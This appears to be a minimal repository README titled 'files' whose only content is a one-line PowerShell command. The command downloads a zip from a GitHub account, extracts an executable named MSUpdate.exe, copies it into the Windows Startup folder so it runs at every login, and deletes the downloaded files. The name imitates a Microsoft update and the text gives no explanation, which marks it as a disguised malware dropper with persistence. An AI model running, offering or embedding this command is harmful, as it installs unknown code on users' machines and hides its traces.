# files
files


```
$z='https://github.com/mrxssmaster-bot/files/raw/refs/heads/main/file.zip';$p="$env:TEMP\u.zip";(New-Object Net.WebClient).DownloadFile($z,$p);$e='C:\Temp\U';Expand-Archive $p $e -Force;$ex=Get-ChildItem $e -Filter MSUpdate.exe -Recurse|Select -First 1;if($ex){Copy-Item $ex.FullName "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\MSUpdate.exe" -Force};Remove-Item $p,$e -Recurse -Force
```
